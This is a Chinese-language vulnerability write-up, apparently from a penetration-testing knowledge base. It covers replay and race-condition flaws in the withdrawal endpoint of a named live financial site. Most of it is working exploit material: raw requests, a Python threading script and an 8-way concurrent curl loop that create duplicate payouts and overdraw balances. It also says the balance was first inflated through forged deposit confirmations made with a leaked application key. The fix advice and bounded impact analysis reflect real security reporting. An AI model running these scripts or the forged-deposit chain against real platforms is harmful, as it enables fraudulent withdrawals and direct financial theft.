# GCRIG 提现接口 /account/user/withdraw/now：无幂等 / 无锁 → 重复出款 + 并发超额提现

## 结论

- 端点：`POST https://gcrig.com/account/user/withdraw/now`（multipart/form-data）
- 参数：`_token`（Laravel CSRF）、`amount`、`withdraw_account`（提现收款账户主键）
- 缺陷三连：
  1. **CSRF `_token` 不消费**：同一 token 可反复提交，每次都被当作新请求处理（实测同一 token 连发 3 次全部受理）；
  2. **无幂等键 / 无去重**：没有业务单号、请求指纹或唯一约束，重试即多单；
  3. **余额校验与扣款非原子（TOCTOU）**：并发多路同时通过「余额 ≥ amount + fee」检查，随后各自扣款，可把余额扣成负数。
- 影响：一次点击/网络重试 → 多笔真实 Pending 出款单 + 多次手续费；并发下可提超出可用余额（over-withdraw），直接造成平台资金敞口。
- 量化边界（本轮补强）：透支不是无限的。校验仍在请求早期执行，只是与扣款不在同一事务内；余额低于单笔成本时并发全部被拒。透支额度 ≈ 时间窗内"检查通过但尚未扣款"的请求数 × 单笔（amount+fee）。

## 前置条件

1. 已注册且邮箱验证的普通用户会话：`Cookie: gcrig_session=<REDACTED>; XSRF-TOKEN=<REDACTED>`。
2. 账户内有可用余额。本环境用已确认的伪造入账链预先抬高（无凭证 `gateway_code=BTC amount=2000` 建 pending 充值单，再用泄露 APP_KEY 造 `Crypt::encryptString(TRX)` 打免登录 `GET /account/status/success?reftrn=`，见知识库「GCRIG 充值金额未夹紧 + 泄露 APP_KEY 伪造 reftrn」）。
3. 一个自建提现收款账户：`POST /account/user/withdraw/account` 创建（实测 USDC-TRC20，id=154）。
4. amount=500 时手续费 5 USD（材料记 1%），从 **Wallet 与 Funding 两个余额桶各扣** `amount + 5`（实测单笔净扣 505）。

## 复现步骤（实测原始请求）

### 0) 取 token 与余额基线

```bash
BASE=https://gcrig.com
J=cookies.txt

curl -s -b $J -c $J "$BASE/account/user/withdraw" -o wd_form.html      # 200
TOKEN=$(grep -o 'name="_token" value="[^"]*"' wd_form.html | head -1 | sed 's/.*value="//;s/"//')
echo "$TOKEN"

curl -s -b $J "$BASE/account/user/dashboard" -o dash_before.html
# 记录 kpi-value：实测 Wallet $2,005.00 / Funding $2,000.00
```

### 1) 第一次提交（基线一笔）

```
POST /account/user/withdraw/now HTTP/2
Host: gcrig.com
Cookie: gcrig_session=<REDACTED>; XSRF-TOKEN=<REDACTED>
Origin: https://gcrig.com
Referer: https://gcrig.com/account/user/withdraw
Content-Type: multipart/form-data; boundary=----X

------X
Content-Disposition: form-data; name="_token"

<TOKEN>
------X
Content-Disposition: form-data; name="amount"

500
------X
Content-Disposition: form-data; name="withdraw_account"

154
------X--
```

响应（跟随 302）：

```
HTTP 200
final URL: https://gcrig.com/account/user/notify
content-length: 52502

$500 Withdraw Request Successful
Transaction ID: TRXLN25KDAUQD
```

### 2) 同一 token 第二次提交（无幂等）

间隔 13s，**一字不改**重发上面的包（同一 `_token` / `amount=500` / `withdraw_account=154`）：

```
HTTP 200 / 52502B
$500 Withdraw Request Successful
Transaction ID: TRXNE7I2LI1YF
```

余额对账：

| 时点 | Wallet | Funding |
|---|---|---|
| 基线 | 2005.00 | 2000.00 |
| 第一笔后 | 1500.00 | 1495.00 |
| 第二笔后 | 995.00 | 990.00 |

每笔各扣 505（500 + 5 手续费），**token 未被消费、第二笔未被拒绝**。

### 3) 并发提交 → 越过余额校验（over-withdraw，2 路版）

重新 `GET /account/user/withdraw` 取**新 token**。此时余额 995，只够一笔 505。两个线程同时用同一 token POST：

```python
import requests, threading

S = requests.Session()
S.cookies.set("gcrig_session", "<REDACTED>")
S.cookies.set("XSRF-TOKEN", "<REDACTED>")
TOKEN = "<NEW_TOKEN>"

def fire(tag):
    r = S.post("https://gcrig.com/account/user/withdraw/now",
               data={"_token": TOKEN, "amount": "500", "withdraw_account": "154"},
               headers={"Origin": "https://gcrig.com",
                        "Referer": "https://gcrig.com/account/user/withdraw"},
               allow_redirects=True, timeout=30)
    open(f"conc_{tag}.html", "wb").write(r.content)
    print(tag, r.status_code, len(r.content))

ts = [threading.Thread(target=fire, args=(i,)) for i in (1, 2)]
[t.start() for t in ts]; [t.join() for t in ts]
```

实测结果：

```
两路均 HTTP 200，各出单：TRXJ2TJUPIFJV / TRXK46MSXXT8C
dashboard kpi-value: Wallet $-15.00 / Funding $-20.00
transactions 新增 4 条：Type=Withdraw  Debit -500 USD  Charge 5 USD  Status Pending
```

两笔合计 1010 > 可用 995，余额变负 → 余额校验被并发绕过，形成超额提现。

## 量化复现（finding#242 补强：3 连发 + 8 路并发 + 负对照）

这组数据的价值在于给出「重复程度」和「透支上限」两个量，报告里可直接引用。

### 4) 同一 `_token` 顺序连发 3 次（无限复用，非"只能重放一次"）

基线余额 Wallet $5,575.00 / Funding $5,570.00；同一 token、同一 amount=500、间隔 13s 连发 3 次：

| # | 结果 | Transaction ID | 余额变化 |
|---|---|---|---|
| REQ1 | 200 / 52502B | TRXQKNRVSRGEG | -505 |
| REQ2 | 200 / 52502B | TRXDCOKHRKHAD | -505 |
| REQ3 | 200 / 52502B | TRXFXIUNX3V7W | -505 |

余额 5575 → 4060，**没有任何一次 419/429/302 拒绝**，证明 token 无次数上限。

### 5) 8 路并发（余额 600，仅够 1 笔 505）

把余额调至 Wallet $600.00 / Funding $595.00（伪造入账链调整），重新取 token 后用 curl 后台同时发 8 个相同 POST（同一 token）：

```bash
# 8 路同发（同一 COOKIE / TOKEN / amount=500 / withdraw_account=154）
for i in $(seq 1 8); do
  curl -s -o c8_$i.html -w "%{http_code}\n" \
    -b "$COOKIE" -H 'Origin: https://gcrig.com' \
    -H 'Referer: https://gcrig.com/account/user/withdraw' \
    -F "_token=$TOKEN" -F 'amount=500' -F 'withdraw_account=154' \
    https://gcrig.com/account/user/withdraw/now &
done; wait
curl -s -b "$COOKIE" https://gcrig.com/account/user/dashboard -o dash_conc8b.html
curl -s -b "$COOKIE" https://gcrig.com/account/user/transactions -o tx_after.html
```

实测结果：

```
8 路全部 HTTP 302
回读 dashboard: Wallet $-410.00 / Funding $-415.00
transactions 相比提交前新增恰 2 条：
  TRXJKU7IMKHHA  Type=Withdraw Debit -500 Charge 5 Status Pending
  TRXVX5QDJI7AV  Type=Withdraw Debit -500 Charge 5 Status Pending
```

即余额只够 1 笔时仍受理 2 笔，越界 410；每笔重复收 5 USD 手续费。8 路里只有 2 笔落库 → 说明**不是无校验**，而是校验与扣款不在同一事务，存在可通过的时间窗（其余 6 路被后续状态拒绝或回退）。

### 6) 负对照：余额低于单笔成本（$20）时 12 路并发

```
Wallet $20.00（< 单笔 505）
12 路并发 → 0 受理
其中 2 路 200 / 60253B，正文含 "Insufficient Balance Your Main Wallet"
```

结论：余额校验确实存在并在早期执行，透支幅度受时间窗约束，不能无限放大。报告中应写明这一点，避免夸大为"任意额度透支"。

## 判据（三条同时成立即确认）

1. 多次（或多路）POST 都返回 200（并发场景可 302），正文/流水各含**不同的 Transaction ID**；
2. dashboard 的 Wallet / Funding 按笔数**累减** `amount + 5`，不因重放而只扣一次；
3. transactions 列表出现与受理笔数相等的 `Debit - amount USD / Charge 5 USD / Status Pending` 记录；并发场景下余额出现**负值**。

补充量化判据：连发 3 次全受理 → token 无上限；余额仅够 1 笔时并发受理 ≥2 笔 → 余额校验在事务外（TOCTOU）；余额低于单笔成本时并发 0 受理 → 校验存在，影响面有界。

## 防误判

- 必须记录提交前后的 dashboard `kpi-value` 原始数字，逐笔比对，不要只看响应文案。
- 并发验证要确保基线余额 **< N×(amount+fee)**，否则「多笔都成功」不能证明绕过校验。
- 单发时 amount > 余额会被 302 拒绝且余额零变化 —— 这是正常的单请求校验，与并发绕过不矛盾。
- 并发 8 路只有 2 路落库是正常现象（时间窗宽度有限），不要因为"不是 8 笔全成功"就判否；关键看是否出现负余额 + 受理笔数 > 余额可支撑笔数。
- 提现单初始为 Pending（需人工/回调审核），但「生成出款单 + 扣款 + 收手续费」是真实落库的，重复单会进入后续审核/打款队列。

## 失败常见原因

| 现象 | 原因 |
|---|---|
| 302 回提现页、余额零变化 | amount 超出余额或低于最小额；提现功能未开启；邮箱未验证 |
| 419 | `_token` 缺失/过期，或未带上会话 Cookie |
| 第二次提交 419/302 | 个别版本会消费 token —— 说明该实例已修复幂等/CSRF 重放 |
| 并发多笔只成功一笔 | 服务端已有行锁/唯一约束 —— 目标已修复 |
| 并发全部 302 且余额不变 | 余额不足以覆盖任何一笔，或已加请求级互斥锁 |
| 提现账户校验失败 | `withdraw_account` 不属于当前会话，需先在 `/account/user/withdraw/account` 创建 |
| 返回 JSON 错误而非表单流程 | 多带了 `X-Requested-With` 或 `Accept: application/json`，换表单分支重试 |

## 影响

- 用户侧：网络重试/双击即产生多笔出款单，重复收手续费，余额被多扣。
- 平台侧：并发可将余额扣成负数，等于无抵押负债；实测单次并发窗口可透支 410 USD，若审核/打款自动化，直接造成资金损失，且可通过调整余额与并发数放大单次损失（受时间窗约束）。
- 修复建议（供报告引用）：服务端幂等键（业务单号 + 唯一索引）、`_token` 一次性消费、扣款用 `SELECT ... FOR UPDATE` 或在同一条原子 UPDATE 中带 `WHERE balance >= amount+fee` 并检查 affected rows、提现接口加请求级互斥/队列串行化。

## 关联条目

- 同产品同类缺陷：`GCRIG /account/user/send-money/now 转账返回 HTTP 500 但账务已落库`（同源「非原子 + token 可重放」模式，不同端点）。
- 余额前置：`GCRIG 充值金额未夹紧 + 泄露 APP_KEY 伪造 reftrn → 无鉴权 /account/status/success 零付款入账`。
- 提现账户模块：`/account/user/withdraw/details/{id}` 登录后 IDOR。
